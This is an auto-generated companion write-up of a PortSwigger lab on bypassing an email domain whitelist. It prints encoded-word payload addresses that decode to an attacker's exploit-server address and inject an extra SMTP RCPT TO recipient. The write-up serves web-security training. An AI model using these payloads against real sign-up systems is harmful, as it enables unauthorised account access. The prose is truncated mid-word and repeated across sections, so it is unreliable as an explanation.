# Bypassing access controls using email address parsing discrepancies

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-559680754C341B01`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Business-Logic-Vulnerabilities/BLV-12/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Business-Logic-Vulnerabilities/BLV-12/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Bypassing access controls using email address parsing discrepancies! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Bypassing access controls using email address parsing discrepancies! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Objective

Reproduce the documented solution for Bypassing access controls using email address parsing discrepancies and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Exploitation
- Exploitation (command 2)

## Phases

### enumeration: Enumeration

Register page: In here, we can see that it's using domain ginandjuice.shop as the whitelisted domain. We can try to register an account with a non whitelisted email domain: As expected, only domain ginandjuice.shop is allowed. Hmm... Can we bypass that validation? Some websites parse email addresses to extract the domain and determine which organization the email owner belongs to. While this process may initially seem straightforward, it is actually very complex, even for valid RFC-compliant add

Documented artifact:
=?utf-8?q?=41=41=41=41?=foobar@exploit-0ac2002e03c9d0f280d00cad01a10080.exploit-server.net

### enumeration: Enumeration (command 2)

Register page: In here, we can see that it's using domain ginandjuice.shop as the whitelisted domain. We can try to register an account with a non whitelisted email domain: As expected, only domain ginandjuice.shop is allowed. Hmm... Can we bypass that validation? Some websites parse email addresses to extract the domain and determine which organization the email owner belongs to. While this process may initially seem straightforward, it is actually very complex, even for valid RFC-compliant add

Documented artifact:
=?utf-8?b?QUFBQQ==?=foobar@exploit-0ac2002e03c9d0f280d00cad01a10080.exploit-server.net

### exploitation: Exploitation

Armed with the above information, we now know that the application's email parser supports encoded-word, which means we can try to leverage that to bypass the email domain whitelist! According to the Splitting the Email Atom research blog post, we can try to do that with base64 encode our attacker email address attacker@exploit-[...].exploit-server.net, and let the email parser to base64 decode the encoded-word. Moreover, we can also inject our own RCPT TO command in the SMTP conversation. Imagi

Documented artifact:
=?utf-8?b?YXR0YWNrZXJAZXhwbG9pdC0wYWMyMDAyZTAzYzlkMGYyODBkMDBjYWQwMWExMDA4MC5leHBsb2l0LXNlcnZlci5uZXQg?=foobar@ginandjuice.shop

**Expected:** RCPT TO "foobar@ginandjuice.shop"
...
RCPT TO "attacker@exploit-0ac2002e03c9d0f280d00cad01a10080.exploit-server.net foobar@ginandjuice.shop"

### exploitation: Exploitation (command 2)

Armed with the above information, we now know that the application's email parser supports encoded-word, which means we can try to leverage that to bypass the email domain whitelist! According to the Splitting the Email Atom research blog post, we can try to do that with base64 encode our attacker email address attacker@exploit-[...].exploit-server.net, and let the email parser to base64 decode the encoded-word. Moreover, we can also inject our own RCPT TO command in the SMTP conversation. Imagi

Documented artifact:
attacker@exploit-0ac2002e03c9d0f280d00cad01a10080.exploit-server.net

**Expected:** RCPT TO "foobar@ginandjuice.shop"
...
RCPT TO "attacker@exploit-0ac2002e03c9d0f280d00cad01a10080.exploit-server.net foobar@ginandjuice.shop"

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Business-Logic-Vulnerabilities/BLV-12/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Business-Logic-Vulnerabilities/BLV-12/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
